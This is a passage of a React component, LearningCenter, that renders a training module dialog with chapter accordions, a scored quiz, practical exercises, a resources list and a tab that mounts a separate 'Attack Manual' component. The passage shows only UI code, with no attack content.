              </Typography>
            </Box>
            <IconButton onClick={() => setLearningDialog(false)}>
              <CloseIcon />
            </IconButton>
          </Box>
        </DialogTitle>
        
        <DialogContent>
          {selectedModule && (
            <Box>
              {/* Module Info */}
              <Box sx={{ mb: 3 }}>
                <Typography variant="body1" paragraph>
                  {selectedModule.description}
                </Typography>
                <Box sx={{ display: 'flex', gap: 1, mb: 2 }}>
                  <Chip label={selectedModule.difficulty} size="small" />
                  <Chip label={selectedModule.estimatedTime} size="small" variant="outlined" />
                  <Chip label={`${selectedModule.chapters.length} chapters`} size="small" variant="outlined" />
                </Box>
                {selectedModule.prerequisites.length > 0 && (
                  <Alert severity="info" sx={{ mt: 2 }}>
                    <Typography variant="subtitle2">Prerequisites:</Typography>
                    <Typography variant="body2">
                      {selectedModule.prerequisites.join(', ')}
                    </Typography>
                  </Alert>
                )}
              </Box>

              {/* Tabs */}
              <Box sx={{ borderBottom: 1, borderColor: 'divider' }}>
                <Tabs value={tabValue} onChange={handleTabChange}>
                  <Tab label="Chapters" icon={<BookIcon />} />
                  <Tab label="Quiz" icon={<QuizIcon />} />
                  <Tab label="Exercises" icon={<AssignmentIcon />} />
                  <Tab label="Resources" icon={<DocumentIcon />} />
                  <Tab label="Attack Manual" icon={<SecurityIcon />} />
                </Tabs>
              </Box>

              {/* Chapters Tab */}
              <TabPanel value={tabValue} index={0}>
                <Box>
                  {selectedModule.chapters.map((chapter, index) => (
                    <Accordion 
                      key={chapter.id}
                      expanded={currentChapter === index}
                      onChange={() => setCurrentChapter(index)}
                    >
                      <AccordionSummary expandIcon={<ExpandMoreIcon />}>
                        <Box sx={{ display: 'flex', alignItems: 'center', width: '100%' }}>
                          <Typography variant="h6" sx={{ flexGrow: 1 }}>
                            {index + 1}. {chapter.title}
                          </Typography>
                          {completedChapters.has(chapter.id) && (
                            <CompletedIcon color="success" sx={{ ml: 2 }} />
                          )}
                        </Box>
                      </AccordionSummary>
                      <AccordionDetails>
                        <Box>
                          <Typography variant="body1" paragraph sx={{ whiteSpace: 'pre-line' }}>
                            {chapter.content}
                          </Typography>

                          {/* Code Examples */}
                          {chapter.codeExamples && chapter.codeExamples.length > 0 && (
                            <Box sx={{ mt: 3 }}>
                              <Typography variant="h6" gutterBottom>
                                <CodeIcon sx={{ mr: 1, verticalAlign: 'middle' }} />
                                Code Examples
                              </Typography>
                              {chapter.codeExamples.map((example, idx) => (
                                <Box key={idx} sx={{ mb: 2 }}>
                                  <Typography variant="subtitle2" gutterBottom>
                                    {example.title}
                                  </Typography>
                                  <Paper sx={{ p: 2, backgroundColor: '#1e1e1e', color: '#fff', mb: 1 }}>
                                    <pre style={{ margin: 0, fontSize: '14px', overflow: 'auto' }}>
                                      {example.code}
                                    </pre>
                                  </Paper>
                                  <Typography variant="body2" color="text.secondary">
                                    {example.explanation}
                                  </Typography>
                                </Box>
                              ))}
                            </Box>
                          )}

                          {/* Tips */}
                          {chapter.tips && chapter.tips.length > 0 && (
                            <Box sx={{ mt: 3 }}>
                              <Typography variant="h6" gutterBottom>
                                <TipIcon sx={{ mr: 1, verticalAlign: 'middle' }} />
                                Tips
                              </Typography>
                              <List>
                                {chapter.tips.map((tip, idx) => (
                                  <ListItem key={idx}>
                                    <ListItemIcon>
                                      <TipIcon color="info" />
                                    </ListItemIcon>
                                    <ListItemText primary={tip} />
                                  </ListItem>
                                ))}
                              </List>
                            </Box>
                          )}

                          {/* Warnings */}
                          {chapter.warnings && chapter.warnings.length > 0 && (
                            <Box sx={{ mt: 3 }}>
                              <Typography variant="h6" gutterBottom>
                                <WarningIcon sx={{ mr: 1, verticalAlign: 'middle' }} />
                                Important Warnings
                              </Typography>
                              <List>
                                {chapter.warnings.map((warning, idx) => (
                                  <ListItem key={idx}>
                                    <ListItemIcon>
                                      <WarningIcon color="warning" />
                                    </ListItemIcon>
                                    <ListItemText primary={warning} />
                                  </ListItem>
                                ))}
                              </List>
                            </Box>
                          )}

                          <Box sx={{ mt: 3 }}>
                            <Button
                              variant="contained"
                              onClick={() => handleChapterComplete(chapter.id)}
                              disabled={completedChapters.has(chapter.id)}
                            >
                              {completedChapters.has(chapter.id) ? 'Completed' : 'Mark as Complete'}
                            </Button>
                          </Box>
                        </Box>
                      </AccordionDetails>
                    </Accordion>
                  ))}
                </Box>
              </TabPanel>

              {/* Quiz Tab */}
              <TabPanel value={tabValue} index={1}>
                <Box>
                  <Typography variant="h6" gutterBottom>
                    Knowledge Check Quiz
                  </Typography>
                  {selectedModule.quiz.map((question, index) => (
                    <Card key={question.id} sx={{ mb: 2 }}>
                      <CardContent>
                        <Typography variant="subtitle1" gutterBottom>
                          {index + 1}. {question.question}
                        </Typography>
                        <Box>
                          {question.options.map((option, optionIndex) => (
                            <Button
                              key={optionIndex}
                              variant={userAnswers[question.id] === optionIndex ? "contained" : "outlined"}
                              onClick={() => handleQuizAnswer(question.id, optionIndex)}
                              sx={{ display: 'block', mb: 1, textAlign: 'left' }}
                              fullWidth
                            >
                              {option}
                            </Button>
                          ))}
                        </Box>
                        {userAnswers[question.id] !== undefined && (
                          <Alert 
                            severity={userAnswers[question.id] === question.correctAnswer ? "success" : "error"}
                            sx={{ mt: 2 }}
                          >
                            {question.explanation}
                          </Alert>
                        )}
                      </CardContent>
                    </Card>
                  ))}
                  
                  {Object.keys(userAnswers).length === selectedModule.quiz.length && (
                    <Card sx={{ mt: 2 }}>
                      <CardContent>
                        <Typography variant="h6" gutterBottom>
                          Quiz Results
                        </Typography>
                        <Box sx={{ display: 'flex', alignItems: 'center', gap: 2 }}>
                          <Typography variant="h4">
                            {calculateQuizScore().toFixed(0)}%
                          </Typography>
                          <Rating
                            value={calculateQuizScore() / 20}
                            readOnly
                            max={5}
                          />
                        </Box>
                      </CardContent>
                    </Card>
                  )}
                </Box>
              </TabPanel>

              {/* Exercises Tab */}
              <TabPanel value={tabValue} index={2}>
                <Box>
                  <Typography variant="h6" gutterBottom>
                    Practical Exercises
                  </Typography>
                  {selectedModule.practicalExercises.map((exercise) => (
                    <Card key={exercise.id} sx={{ mb: 2 }}>
                      <CardContent>
                        <Box sx={{ display: 'flex', alignItems: 'center', mb: 2 }}>
                          <Typography variant="h6" sx={{ flexGrow: 1 }}>
                            {exercise.title}
                          </Typography>
                          <Chip label={exercise.difficulty} size="small" />
                        </Box>
                        <Typography variant="body1" paragraph>
                          {exercise.description}
                        </Typography>
                        <Typography variant="subtitle2" gutterBottom>
                          Instructions:
                        </Typography>
                        <List>
                          {exercise.instructions.map((instruction, index) => (
                            <ListItem key={index}>
                              <ListItemIcon>
                                <Typography variant="body2">{index + 1}.</Typography>
                              </ListItemIcon>
                              <ListItemText primary={instruction} />
                            </ListItem>
                          ))}
                        </List>
                        <Alert severity="info" sx={{ mt: 2 }}>
                          <Typography variant="subtitle2">Expected Outcome:</Typography>
                          <Typography variant="body2">{exercise.expectedOutcome}</Typography>
                        </Alert>
                      </CardContent>
                    </Card>
                  ))}
                </Box>
              </TabPanel>

              {/* Resources Tab */}
              <TabPanel value={tabValue} index={3}>
                <Box>
                  <Typography variant="h6" gutterBottom>
                    Additional Resources
                  </Typography>
                  {selectedModule.resources.map((resource, index) => (
                    <Card key={index} sx={{ mb: 2 }}>
                      <CardContent>
                        <Box sx={{ display: 'flex', alignItems: 'center', mb: 1 }}>
                          {resource.type === 'video' && <VideoIcon sx={{ mr: 1 }} />}
                          {resource.type === 'document' && <DocumentIcon sx={{ mr: 1 }} />}
                          {resource.type === 'tool' && <CodeIcon sx={{ mr: 1 }} />}
                          {resource.type === 'website' && <SecurityIcon sx={{ mr: 1 }} />}
                          <Typography variant="h6">
                            {resource.title}
                          </Typography>
                        </Box>
                        <Typography variant="body2" paragraph>
                          {resource.description}
                        </Typography>
                        <Button
                          variant="outlined"
                          href={resource.url}
                          target="_blank"
                          rel="noopener noreferrer"
                        >
                          Open Resource
                        </Button>
                      </CardContent>
                    </Card>
                  ))}
                </Box>
              </TabPanel>

              {/* Attack Manual Tab */}
              <TabPanel value={tabValue} index={4}>
                <AttackManual
                  language={language}
                  onLanguageChange={setLanguage}
                />
              </TabPanel>
            </Box>
          )}
        </DialogContent>
      </Dialog>
    </Box>
  );
};

export default LearningCenter;
